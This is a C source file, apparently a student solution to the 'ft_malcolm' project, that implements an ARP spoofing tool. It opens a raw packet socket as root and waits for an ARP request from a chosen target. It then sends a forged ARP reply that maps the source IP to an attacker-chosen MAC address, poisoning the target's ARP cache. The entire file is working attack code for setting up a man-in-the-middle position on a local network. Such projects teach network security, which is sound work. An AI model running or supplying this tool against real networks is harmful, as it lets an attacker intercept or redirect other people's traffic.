#include "ft_malcolm.h"

static volatile sig_atomic_t g_running = 1;

static void	on_signal(int signal_number)
{
	(void)signal_number;
	g_running = 0;
}

static int	fail(const char *message)
{
	fprintf(stderr, "ft_malcolm: %s\n", message);
	return (1);
}

static int	find_interface(struct in_addr source, struct in_addr target, char name[IFNAMSIZ], unsigned int *index)
{
	struct ifaddrs	*all;
	struct ifaddrs	*it;
	struct in_addr	address;
	struct in_addr	mask;
	int				found;

	if (getifaddrs(&all) < 0)
		return (0);
	
	found = 0;
	it = all;
	while (it)
	{
		if (it->ifa_addr && it->ifa_netmask && it->ifa_addr->sa_family == AF_INET && !(it->ifa_flags & IFF_LOOPBACK))
		{
			address = ((struct sockaddr_in *)it->ifa_addr)->sin_addr;
			mask = ((struct sockaddr_in *)it->ifa_netmask)->sin_addr;
			if ((source.s_addr & mask.s_addr) == (address.s_addr & mask.s_addr) && (target.s_addr & mask.s_addr) == (address.s_addr & mask.s_addr))
			{
				if (strlen(it->ifa_name) < IFNAMSIZ)
				{
					strcpy(name, it->ifa_name);
					*index = if_nametoindex(name);
					if (*index)
						found = 1;
				}
				break;
			}
		}
		it = it->ifa_next;
	}
	freeifaddrs(all);
	return (found);
}

static int	is_target_request(const arp_frame *frame, struct in_addr source, struct in_addr target, const uint8_t target_mac[6])
{
	if (ntohs(frame->eth.ether_type) != ETHERTYPE_ARP
		|| ntohs(frame->arp.arp_hrd) != ARPHRD_ETHER
		|| ntohs(frame->arp.arp_pro) != ETHERTYPE_IP
		|| frame->arp.arp_hln != 6 || frame->arp.arp_pln != 4
		|| ntohs(frame->arp.arp_op) != ARPOP_REQUEST)
		return 0;
	
	if (memcmp(frame->arp.arp_tpa, &source.s_addr, 4) != 0 || memcmp(frame->arp.arp_spa, &target.s_addr, 4) != 0)
		return 0;
	
	return (memcmp(frame->arp.arp_sha, target_mac, 6) == 0 && memcmp(frame->eth.ether_shost, target_mac, 6) == 0);
}

static int	send_reply(int fd, unsigned int ifindex, const arp_frame *request, struct in_addr source, const uint8_t source_mac[6])
{
	arp_frame				 reply;
	struct sockaddr_ll	 destination;

	memset(&reply, 0, sizeof(reply));
	memcpy(reply.eth.ether_dhost, request->eth.ether_shost, 6);
	memcpy(reply.eth.ether_shost, source_mac, 6);
	
	reply.eth.ether_type = htons(ETHERTYPE_ARP);
	reply.arp.arp_hrd = htons(ARPHRD_ETHER);
	reply.arp.arp_pro = htons(ETHERTYPE_IP);
	reply.arp.arp_hln = 6;
	reply.arp.arp_pln = 4;
	reply.arp.arp_op = htons(ARPOP_REPLY);
	
	memcpy(reply.arp.arp_sha, source_mac, 6);
	memcpy(&reply.arp.arp_spa, &source.s_addr, 4);
	memcpy(reply.arp.arp_tha, request->arp.arp_sha, 6);
	memcpy(&reply.arp.arp_tpa, &request->arp.arp_spa, 4);
	memset(&destination, 0, sizeof(destination));
	
	destination.sll_family = AF_PACKET;
	destination.sll_protocol = htons(ETH_P_ARP);
	destination.sll_ifindex = (int)ifindex;
	destination.sll_halen = 6;
	memcpy(destination.sll_addr, request->eth.ether_shost, 6);
	
	if (sendto(fd, &reply, sizeof(reply), 0, (struct sockaddr *)&destination, sizeof(destination)) < 0)
		return 0;
	
	return 1;
}

int	main(int argc, char **argv)
{
	struct in_addr		source;
	struct in_addr		target;
	uint8_t				source_mac[6];
	uint8_t				target_mac[6];
	char				interface[IFNAMSIZ];
	unsigned int		ifindex;
	struct sigaction	action;
	struct sockaddr_ll	from;
	socklen_t			from_len;
	arp_frame			frame;
	ssize_t				size;
	int					fd;

	if (argc != 5)
		return fail("Usage: ./ft_malcolm source_ip source_mac target_ip target_mac");
	
	// parse and load ips and macs
	if (inet_pton(AF_INET, argv[1], &source) != 1)
	{
		fprintf(stderr, "ft_malcolm: unknown host or invalid IP address: (%s).\n", argv[1]);
		return 1;
	}
	if (!parse_mac(argv[2], source_mac))
	{
		fprintf(stderr, "ft_malcolm: invalid mac address: (%s)\n", argv[2]);
		return 1;
	}
	if (inet_pton(AF_INET, argv[3], &target) != 1)
	{
		fprintf(stderr, "ft_malcolm: unknown host or invalid IP address: (%s).\n", argv[3]);
		return (1);
	}
	if (!parse_mac(argv[4], target_mac))
	{
		fprintf(stderr, "ft_malcolm: invalid mac address: (%s)\n", argv[4]);
		return (1);
	}

	// check root
	if (getuid() != 0)
		return (fail("must be run as root to capture and send ARP packets"));
	
	if (!find_interface(source, target, interface, &ifindex))
		return (fail("no available interface found for the source and target addresses"));
	
	printf("Found available interface: %s\n", interface);
	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
	if (fd < 0)
	{
		fprintf(stderr, "ft_malcolm: socket: %s\n", strerror(errno));
		return (1);
	}
	memset(&action, 0, sizeof(action));
	
	// detect ctrlc
	action.sa_handler = on_signal;


	sigemptyset(&action.sa_mask);
	if (sigaction(SIGINT, &action, NULL) < 0)
	{
		fprintf(stderr, "ft_malcolm: sigaction: %s\n", strerror(errno));
		close(fd);
		return (1);
	}

	while (g_running)
	{
		from_len = sizeof(from);
		size = recvfrom(fd, &frame, sizeof(frame), 0, (struct sockaddr *)&from, &from_len);
		if (size < 0)
		{
			if (errno == EINTR && !g_running)
				break;
			if (errno == EINTR)
				continue;
			
			fprintf(stderr, "ft_malcolm: recvfrom: %s\n", strerror(errno));
			close(fd);
			return 1;
		}

		if ((size_t)size < sizeof(frame) || from.sll_ifindex != (int)ifindex || !is_target_request(&frame, source, target, target_mac))
			continue;

		printf("An ARP request has been broadcast.\n");
		printf("mac address of request: %s\n", argv[4]);
		printf("Now sending an ARP reply to the target address with spoofed source, please wait...\n");
		if (!send_reply(fd, ifindex, &frame, source, source_mac))
		{
			fprintf(stderr, "ft_malcolm: sendto: %s\n", strerror(errno));
			close(fd);
			return 1;
		}
		printf("Sent an ARP reply packet, you may now check the arp table on the target.\n");
		break;
	}
	
	close(fd);
	printf("Exiting program...\n");
	return 0;
}
